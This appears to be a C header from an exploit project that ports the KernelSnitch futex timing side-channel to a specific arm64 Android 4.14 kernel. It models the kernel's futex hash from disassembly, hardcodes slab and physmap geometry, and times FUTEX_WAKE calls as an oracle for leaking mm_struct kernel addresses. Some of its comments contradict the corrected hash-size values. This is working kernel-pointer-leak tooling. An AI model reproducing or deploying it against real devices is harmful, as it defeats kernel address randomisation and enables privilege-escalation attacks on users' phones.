/* ks_x70.h — KernelSnitch port for X70 4.14.186 (arm64, VA39)
 * Method inherited from pd2241 5.15 reference kernelsnitch headers. X70 geometry
 * (static verdicts, IDA asm-verified, session 20260903 G4):
 *   futex_hashsize = 2048 (RUNTIME, 20260904 v19/v20/v21 three-way proof;
 *     the old static 256 was a misread of futex_init MOV X7,X2 — X2=2048 not
 *     256; see X70-ANALYSIS.md §13.8. Density 1/2131 + mask-0x7FF 161/161
 *     agreement + asm re-read numentries=low=high=2048 → shift=11. Probes may
 *     still scan with mask 0xFF (implied by any hashsize >= 256), but
 *     collision PREDICTIONS (oracles) must use mask 0x7FF.)
 *   mm slab stride = 0x380 — kmem_cache_create("mm_struct",880,0,0x4042000,0);
 *     0x4042000 = SLAB_HWCACHE_ALIGN|SLAB_PANIC|SLAB_ACCOUNT; SLUB s->size =
 *     ALIGN(880, cache_line) = 896 for cache_line 32/64/128 (all give 896).
 *   sizeof(struct mm_struct) = 880 (0x370) — object size; stride 0x380 is the
 *   inter-object distance; do not confuse the two.
 *   SLAB OBJECTS LIVE IN THE VMALLOC MIRROR — MTK SLUB_MIRROR (v20/v21 leak
 *     both landed at VMALLOC_START(0xFFFFFFE000000000)+~7.77GB; two runs
 *     differed by exactly one stride 0x380 = same 32KB board page, adjacent
 *     objects). Linear-physmap-window scans are blind to the mirror — sweep
 *     the kernel half [0xFFFFFF8000000000, 2^64), or mirror window
 *     [VMALLOC_START, +64GB) first (production path, ~140s).
 * physmap base 0xFFFFFF8000000000 (VA39), DRAM PA [0x40000000, ~0x240000000).
 */
#ifndef KS_X70_H
#define KS_X70_H

#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <pthread.h>
#include <sched.h>
#include <unistd.h>
#include <sys/syscall.h>
#include <sys/mman.h>

#ifndef FUTEX_WAIT_PRIVATE
#define FUTEX_WAIT_PRIVATE 128
#endif
#ifndef FUTEX_WAKE_PRIVATE
#define FUTEX_WAKE_PRIVATE 129
#endif

/* ---------- timing (arm64 cntvct) ---------- */
static inline uint64_t ks_tsc_begin(void) {
  uint64_t v;
  __asm__ volatile("isb" ::: "memory");
  __asm__ volatile("mrs %0, cntvct_el0" : "=r"(v));
  __asm__ volatile("isb" ::: "memory");
  return v;
}
static inline uint64_t ks_tsc_end(void) { return ks_tsc_begin(); }

/* ---------- jenkins jhash2 (identical to kernel) ---------- */
static inline uint32_t ks_rol32(uint32_t w, unsigned s) {
  return (w << (s & 31)) | (w >> ((-s) & 31));
}
#define KS_JHASH_MIX(a,b,c) { \
  a -= c; a ^= ks_rol32(c,4);  c += b; \
  b -= a; b ^= ks_rol32(a,6);  a += c; \
  c -= b; c ^= ks_rol32(b,8);  b += a; \
  a -= c; a ^= ks_rol32(c,16); c += b; \
  b -= a; b ^= ks_rol32(a,19); a += c; \
  c -= b; c ^= ks_rol32(b,4);  b += a; }
#define KS_JHASH_FINAL(a,b,c) { \
  c ^= b; c -= ks_rol32(b,14); \
  a ^= c; a -= ks_rol32(c,11); \
  b ^= a; b -= ks_rol32(a,25); \
  c ^= b; c -= ks_rol32(b,16); \
  a ^= c; a -= ks_rol32(c,4);  \
  b ^= a; b -= ks_rol32(a,14); \
  c ^= b; c -= ks_rol32(b,24); }

static inline uint32_t ks_jhash2(const uint32_t *k, uint32_t len, uint32_t initval) {
  uint32_t a, b, c;
  a = b = c = 0xdeadbeefu + (len << 2) + initval;
  while (len > 3) {
    a += k[0]; b += k[1]; c += k[2];
    KS_JHASH_MIX(a, b, c);
    len -= 3; k += 3;
  }
  switch (len) {
  case 3: c += k[2]; /* fallthrough */
  case 2: b += k[1]; /* fallthrough */
  case 1: a += k[0]; KS_JHASH_FINAL(a, b, c); /* fallthrough */
  case 0: break;
  }
  return c;
}

/* futex key: {u64 ptr; u64 word; u32 offset;} — hash = jhash2(ptr+word, 4, offset) */
/* FULL X70 futex-hash model (asm-proven 20260904, session G4):
 *   get_futex_key PRIVATE fast path (loc_C48→loc_D10): key@0 = *(task+0x558)
 *   = mm (futex_wake's mmdrop(key@0) on the anon-shared variant proves
 *   mm_struct*), key@8 = page-aligned uaddr, key@0x10 = uaddr & 0xFFF — NO
 *   type bits (loc_D10 is a plain return; the "|=2 FUT_OFF_MM" at loc_C88
 *   belongs to the SHARED-on-anon-page fallback, NOT the private path).
 *   jhash2 input k[4] = [LO(key@0), HI(key@0), LO(key@8), HI(key@8)] =
 *   [mm_lo, mm_hi, addr_lo, addr_hi] (register-role mapping pinned by the
 *   first MIX op: SUB W9,W9,W8 → a=LO(key@0), b=HI(key@0), c=LO(key@8);
 *   tail ADD W11,W9,W12 → k[3]=HI(key@8)), length 4 (W8=0xDEADBEFF+initval),
 *   initval = key offset, mask futex_hashsize-1 = 255, bucket stride 64.
 * NOTE: the 5.15 KS reference header hashes {mm,addr} in the same order but
 * carries no offset-type-bit caveat — model here is from THIS kernel's asm. */
static inline uint32_t ks_futex_hash32(uint64_t addr, uint64_t mm) {
  uint64_t word = addr & ~0xFFFULL;
  uint32_t off = (uint32_t)(addr & 0xFFFULL);
  const uint32_t k[4] = { (uint32_t)mm, (uint32_t)(mm >> 32),
                          (uint32_t)word, (uint32_t)(word >> 32) };
  return ks_jhash2(k, 4, off);
}

static inline uint32_t ks_futex_hash(uint64_t addr, uint64_t mm, uint32_t hashsize) {
  return ks_futex_hash32(addr, mm) & (hashsize - 1);
}

/* ---------- X70 geometry (static verdicts, IDA asm-verified 20260903) ----------
 * hashsize=256: futex_init 1<<((-CLZ64(hweight(nr_cpu_ids)<<8 -1))&63), hweight(8)=1;
 *   ALSH("futex",64,numentries=256,0,0,&shift,NULL,low=256,high=256) cannot enlarge.
 * stride=0x380: kmem_cache_create("mm_struct",880,0,0x4042000,0) = HWCACHE_ALIGN|
 *   PANIC|ACCOUNT; SLUB s->size = ALIGN(880, cache_line 32/64/128) = 896 = 0x380. */
#define X70_MM_SZ        0x370   /* sizeof(mm_struct), proc_caches_init verified */
#define X70_MM_STRIDE    0x380   /* SLUB inter-object stride = 896 */
#define X70_MM_MAX_OBJS  36      /* max objects per slab (order-3: 32768/896) */
#define X70_FUTEX_HASHSIZE 2048  /* RUNTIME 20260904 (v19 density + v20/v21 mask-0x7FF
                                  * agreement + futex_init asm re-read), see §13.8 */
#define X70_PHYS_START   0xFFFFFF8000000000ULL            /* VA39 physmap */
#define X70_DRAM_PA_LO   0x40000000ULL                    /* MTK DRAM base */
#define X70_DRAM_PA_HI   0x260000000ULL                   /* 8.5GB window (8GB RAM) */
#define X70_MM_SCAN_LO   (X70_PHYS_START + X70_DRAM_PA_LO)
#define X70_MM_SCAN_HI   (X70_PHYS_START + X70_DRAM_PA_HI)
#define X70_COARSE_SZ    (1ULL << 30)

struct ks_state {
  uint32_t hashsize;       /* arbitrated: 256 or 2048 */
  size_t collisions;
  /* futexes region: 64GB VA, but only map 4GB slices on demand to save RAM.
   * X70 has 8GB RAM; 64GB NOMAP reservation is fine (MAP_NORESERVE). */
  unsigned char *futexes;          /* PROT_NONE reservation */
  unsigned char inc_futex[4096];
  volatile size_t *futex_addrs;    /* collision user addrs [collisions+1] */
  volatile size_t *times;
  size_t total_futexes;
  volatile size_t found;
  volatile uint64_t mm_struct;
};

static inline long ks_futex(uint32_t *uaddr, int op, uint32_t val, void *t,
                            uint32_t *u2, uint32_t v3) {
  return syscall(SYS_futex, uaddr, op, val, t, u2, v3);
}

/* measure FUTEX_WAKE cost on a private futex (bucket occupancy oracle) */
#define KS_REPEAT 128
#define KS_AVG 8
static size_t ks_measure(uint32_t *faddr) {
  size_t t[KS_REPEAT];
  for (size_t i = 0; i < KS_REPEAT; ++i) {
    sched_yield();
    uint64_t t0 = ks_tsc_begin();
    ks_futex(faddr, FUTEX_WAKE_PRIVATE, 0, NULL, NULL, 0);
    uint64_t t1 = ks_tsc_end();
    t[i] = t1 - t0;
  }
  /* median-ish: sort take lowest-avg (reference uses sorted lowest AVG) */
  for (size_t i = 1; i < KS_REPEAT; ++i) {
    size_t k = t[i], j = i;
    while (j > 0 && t[j-1] > k) { t[j] = t[j-1]; --j; }
    t[j] = k;
  }
  size_t s = 0;
  for (size_t i = 0; i < KS_AVG; ++i) s += t[i];
  return s / KS_AVG;
}

#endif /* KS_X70_H */
